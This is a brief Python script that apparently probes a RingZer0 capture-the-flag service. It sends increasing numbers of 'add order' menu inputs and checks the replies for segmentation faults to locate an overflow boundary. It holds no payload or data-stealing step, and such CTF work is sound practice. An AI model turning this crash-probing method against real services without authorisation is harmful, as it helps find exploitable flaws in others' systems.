#!/usr/bin/env python3
import socket
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10235


def rec(sock, seconds=5.0):
    sock.setblocking(False)
    out = b""
    end = time.time() + seconds
    while time.time() < end:
        try:
            d = sock.recv(65536)
            if not d:
                out += b"[EOF]"
                break
            out += d
            end = time.time() + 0.5
        except BlockingIOError:
            time.sleep(0.01)
    sock.setblocking(True)
    return out


def trial(n):
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        rec(s, 0.8)
        script = b""
        for i in range(1, n + 1):
            script += f"3\n{i}\nC{i:03d}\n".encode()
        script += b"1\n4\n"
        s.sendall(script)
        out = rec(s, 10.0)
        print(f"===== n={n} bytes={len(out)} orders={out.count(b'Order no:')} eof={b'[EOF]' in out} segv={b'Segmentation fault' in out} =====")
        tail = out[-2000:].decode("latin1", "replace")
        print(tail)


for n in [80, 100, 120, 126, 127, 128, 129, 150]:
    trial(n)
